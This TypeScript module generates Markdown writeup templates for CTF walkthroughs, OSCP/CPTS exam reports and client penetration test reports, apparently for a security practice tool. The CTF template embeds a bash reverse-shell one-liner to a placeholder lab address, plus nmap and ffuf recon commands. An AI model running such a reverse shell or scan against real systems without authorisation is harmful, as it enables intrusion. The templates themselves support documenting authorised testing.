import type { Machine } from '../types';

export type WriteupTemplateId = 'ctf' | 'exam' | 'pentest';

export const WRITEUP_TEMPLATES: readonly { id: WriteupTemplateId; label: string; description: string }[] = [
  { id: 'ctf', label: 'CTF Walkthrough', description: 'Recon, foothold, privesc & flags' },
  { id: 'exam', label: 'OSCP / CPTS Exam', description: 'Attack chain, proof & vulnerability table' },
  { id: 'pentest', label: 'Client Pentest Report', description: 'Scope, findings matrix & remediation' },
];

export const FINDING_BLOCK_SNIPPET = `\n### [High] Vulnerability Title\n- **Severity:** High | **CWE:** CWE-XXX | **Asset:** \`/endpoint\`\n- **Impact:** What an attacker can achieve.\n\n\`\`\`bash\n# Reproduction PoC\n\`\`\`\n\n> [!TIP] Remediation\n> Concrete fix and verification guidance.\n`;

function fm(m: Machine, fallbackTags: string): string {
  const today = new Date().toISOString().slice(0, 10);
  const tags = m.tags.length > 0 ? m.tags.join(', ') : fallbackTags;
  return `---\ntitle: "${m.platform || 'CTF'} Writeup - ${m.name}"\ntarget_ip: "${m.ip}"\nplatform: "${m.platform}"\nos: "${m.os}"\ndifficulty: "${m.difficulty}"\nstatus: "${m.status}"\nuser_flag: "${m.userFlag || 'FLAG{...}'}"\nroot_flag: "${m.rootFlag || 'FLAG{...}'}"\ntime_spent: "${Math.round(m.timeSpentSeconds / 60)} minutes"\ntags: [${tags}]\ndate: "${today}"\nauthor: "ZeroBox Operator"\n---`;
}

export function generateWriteupTemplate(m: Machine, templateId: WriteupTemplateId = 'ctf'): string {
  const metaLine = `**Target IP:** \`${m.ip}\` | **OS:** ${m.os} | **Platform:** ${m.platform} | **Difficulty:** ${m.difficulty}`;
  const nmapBlock = `\`\`\`bash\n# Fast SYN and Service Version Detection\nnmap -sC -sV -Pn --min-rate 2000 -oN nmap_quick.txt ${m.ip}\n\`\`\`\n\n| Port | Service | Version | Notes / Attack Surface |\n| :--- | :--- | :--- | :--- |\n| 22/tcp | ssh | OpenSSH 8.4p1 | Check banner & key auth |\n| 80/tcp | http | Apache 2.4.41 | Enumerate vhosts & endpoints |`;

  if (templateId === 'exam') {
    return `${fm(m, 'exam, oscp, cpts, report')}\n\n# ${m.name} — Exam Penetration Testing Report\n${metaLine}\n\n---\n\n## 1. Executive Summary & Attack Chain\n- **Attack Chain:** \`Enumeration\` → \`Initial Foothold\` → \`Privilege Escalation\`\n- **Foothold:** [Vulnerability summary]\n- **Privilege Escalation:** [Root escalation summary]\n\n> [!IMPORTANT] Proof Flags\n> User: \`${m.userFlag || 'local.txt'}\` · Root: \`${m.rootFlag || 'proof.txt'}\`\n\n---\n\n## 2. Service Enumeration\n${nmapBlock}\n\n---\n\n## 3. Initial Foothold\n[Root cause, payload, and screenshots]\n\n\`\`\`bash\n# Reproducible exploit command\n\`\`\`\n\n---\n\n## 4. Privilege Escalation\n- [ ] Check \`sudo -l\` / SUID / credentials / services\n\n\`\`\`bash\n# Escalation command & proof\n\`\`\`\n\n---\n\n## 5. Findings Summary & Remediation\n| Finding | Severity | CWE / CVE | Asset | Remediation |\n| :--- | :--- | :--- | :--- | :--- |\n| [Finding] | High | CWE-XXX | \`${m.ip}\` | [Fix] |\n`;
  }

  if (templateId === 'pentest') {
    return `${fm(m, 'pentest, assessment, report')}\n\n# ${m.name} — Penetration Testing Report\n${metaLine}\n\n---\n\n## 1. Scope & Executive Summary\n- **Scope:** \`${m.ip}\` (${m.name}, ${m.os})\n- **Overall Risk:** [Summarize business impact and attack path]\n\n---\n\n## 2. Findings Summary Matrix\n| Finding | Severity | CWE / CVE | Affected Component | Remediation |\n| :--- | :--- | :--- | :--- | :--- |\n| [Primary Finding] | Critical | CWE-XXX | \`/endpoint\` | [Short fix] |\n\n---\n\n## 3. Technical Finding Details${FINDING_BLOCK_SNIPPET}\n---\n\n## 4. Attack Surface & Reconnaissance\n${nmapBlock}\n\n---\n\n## 5. Hardening Roadmap\n- **Immediate (< 24h):** Patch critical flaws & rotate compromised secrets.\n- **Short-Term (< 7d):** Enforce MFA, least privilege & input validation.\n- **Long-Term (< 30d):** Add audit logging & recurring security reviews.\n`;
  }

  return `${fm(m, 'ctf, pentest, writeup')}\n\n# ${m.name} - Writeup & Penetration Testing Report\n${metaLine}\n\n---\n\n## 1. Executive Summary & Difficulty Breakdown\n- **Initial Foothold Vector:** [Brief summary of initial vulnerability, e.g. SQL Injection / LFI / Deserialization]\n- **Privilege Escalation Vector:** [Brief summary of root escalation, e.g. SUID binary / Sudo misconfiguration / ADCS]\n- **Perceived Rating:** ${m.difficulty} (Official) vs ${m.perceivedDifficulty || m.difficulty} (Perceived)\n\n---\n\n## 2. Reconnaissance & Nmap Scan Results\n### TCP All-Ports Scan\n${nmapBlock}\n\n### Web Directory & Endpoint Fuzzing\n\`\`\`bash\nffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://${m.ip}/FUZZ -ac\n\`\`\`\n\n---\n\n## 3. Vulnerability Analysis & Foothold Exploitation\n### Discovery:\n[Detail the attack vector found during enumeration]\n\n### Exploitation Proof-of-Concept:\n\`\`\`bash\n# Reverse Shell or Exploit Execution\nbash -i >& /dev/tcp/10.10.14.X/4444 0>&1\n\`\`\`\n\n### User Flag Loot:\n\`\`\`bash\ncat /home/*/user.txt\n# Flag: ${m.userFlag || 'FLAG{...}'}\n\`\`\`\n\n---\n\n## 4. Privilege Escalation & Proof of Concept\n### Internal Enumeration:\n- [ ] Run LinPEAS / WinPEAS automated audit\n- [ ] Check SUID / Sudo permissions (\`sudo -l\`)\n\`\`\`bash\nsudo -l\n\`\`\`\n\n### Root Escalation:\n[Explain escalation path step by step]\n\n### Root / System Flag:\n\`\`\`bash\ncat /root/root.txt\n# Flag: ${m.rootFlag || 'FLAG{...}'}\n\`\`\`\n\n---\n\n## 5. Post-Exploitation Loot & Lessons Learned\n- **Key Takeaway 1:** Always inspect source comments for credential leaks.\n- **Key Takeaway 2:** Validate wildcard expansions in scheduled crontabs.\n- **Mitigation:** Patch vulnerable services, restrict sudoers configuration, and apply least privilege principles.\n`;
}
